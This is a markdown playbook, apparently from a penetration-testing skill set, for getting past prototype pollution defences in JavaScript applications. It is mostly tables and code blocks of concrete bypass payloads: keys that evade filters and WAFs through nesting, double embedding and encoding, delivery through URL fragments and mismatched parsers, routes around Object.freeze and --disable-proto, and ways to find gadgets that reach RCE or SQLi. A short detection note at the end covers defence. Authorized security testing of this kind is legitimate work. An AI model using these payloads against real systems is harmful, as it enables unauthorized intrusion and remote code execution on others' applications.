# Prototype Pollution Bypass Playbook — `godmode-prototype-pollution`

Full set of sanitizer and defence bypasses. **Authorized testing only.** Each ties to the defence it defeats. Validate against observed behaviour — PP filters are notoriously incomplete.

---

## 1. Key-filter bypasses (the merge/sanitizer blocks a key)

| Defence | Bypass |
|---|---|
| Blocks literal `__proto__` key | Use the traversal route: `constructor.prototype` — `constructor[prototype][x]=y`, `{"constructor":{"prototype":{"x":"y"}}}` |
| One-pass string removal of `__proto__` | `__pro__proto__to__[x]=y` → after removing the inner `__proto__`, a valid `__proto__` remains |
| One-pass removal of `constructor` | `constconstructorructor[prototype][x]=y` |
| Blocks bracket notation | Dot notation: `?__proto__.x=y`; or path-string `{"__proto__.x":"y"}` for dot-prop/set libs |
| Blocks dot notation | Bracket notation: `?__proto__[x]=y` |
| ASCII-key signature (WAF) | URL-encode: `?%5f%5fproto%5f%5f[x]=y`; JSON unicode escape: `{"\u005f\u005fproto\u005f\u005f":{"x":"y"}}` |
| Top-level-only key check | Nest one level: `{"a":{"__proto__":{"x":"y"}}}` — mergers that recurse still reach the prototype |
| Case-normalising filter (rare) | Keys are case-sensitive in JS; `__proto__` has no case variant, so this doesn't help — use the routes above |

```text
# escalation ladder when you don't know the filter:
__proto__[x]=y  ->  constructor[prototype][x]=y  ->  __pro__proto__to__[x]=y
               ->  %5f%5fproto%5f%5f[x]=y        ->  {"a":{"__proto__":{"x":"y"}}}  ->  fragment #__proto__[x]=y
```

---

## 2. Transport / delivery bypasses

```text
# Server-side WAF inspecting the body — deliver client-side so it never reaches the server:
https://app/#__proto__[x]=y              (fragment stays in the browser)
# Parser mismatch — send the payload in the format the WAF doesn't model:
- JSON body when the WAF only parses form bodies (or vice-versa)
- qs nested keys  a[__proto__][x]=y  that a flat parser overlooks
# Content-type confusion so body-parser builds objects the WAF didn't inspect
# Switch the body FORMAT when JSON keys are filtered:
- multipart field names  name="__proto__[x]"  (CVE-2026-45302, CVE-2026-25754)
- YAML uploads with a << merge carrying __proto__ (js-yaml CVE-2025-64718)
```

---

## 3. Runtime-hardening bypasses (the app tried to stop PP)

| Hardening | Route around it |
|---|---|
| `Object.freeze(Object.prototype)` | Pollute a **different** built-in's prototype that wasn't frozen (`Array.prototype`, `Function.prototype`, `String.prototype`) if the gadget reads from it; or find a gadget that uses an own-property default on a fresh object. Freezing only `Object.prototype` is partial. |
| `--disable-proto=delete` / `=throw` | Neutralises the `__proto__` *accessor* — pivot to `constructor.prototype`, which is a normal property traversal and is unaffected. |
| Deno runtime | No `__proto__` accessor by default (GHunter) — only the `constructor.prototype` route applies. |
| ejs >= 3.1.10 / patched template engines | Inherited options are ignored; move to a library gadget (axios, nodemailer, child_process via `fork`) or another engine, and do not report the template gadget. |
| Null-prototype maps (`Object.create(null)`) for input | Only protects that one object — find another merge/clone over a normal `{}` that still reaches a prototype. |
| `structuredClone` / schema-validated input (Ajv `additionalProperties:false`) | These genuinely close the source; look for a *second*, unvalidated input path (headers, a legacy endpoint, a different parser) rather than fighting the hardened one. |
| RASP freezing prototypes at runtime | As with `Object.freeze` — test other built-ins and own-property-default gadgets; note that the control exists in the report. |

---

## 4. Gadget-availability bypasses (source confirmed, no obvious gadget)

```text
- Version-pin: a Silent Spring / GHunter gadget may be patched in the exact runtime -> enumerate with the
  server-side scanner / Dasty findings against the real version, don't assume.
- Chain through a dependency: the app's own code has no gadget, but a bundled library (ejs, nodemailer,
  a template engine, a logger) does — pollute an option that library reads.
- Switch impact class: no RCE gadget doesn't mean no finding — try truthy-flag auth gadgets, a query-arg
  gadget (PP->SQLi), or DoS to prove the source is real and reachable.
- Client-side, non-standard parser syntax: add it as a DOM Invader v3 custom pollution template.
- Server-side, no RCE gadget: Doyensec Gadgets Finder for OOB library gadgets (axios baseURL/proxy,
  nodemailer cc/bcc), then neutralise with a null payload.
```

---

## Detection note (for the report)

Bypasses still leave tells: request keys containing `__proto__`/`constructor`/`prototype` (encoded or nested), a sudden JSON-response-whitespace change (the `json spaces` oracle), `node` spawning a shell/child process right after a polluting request, and anomalous properties appearing across unrelated objects. Tie the route you used to what the client's input validation, WAF, and runtime hardening did or didn't catch.
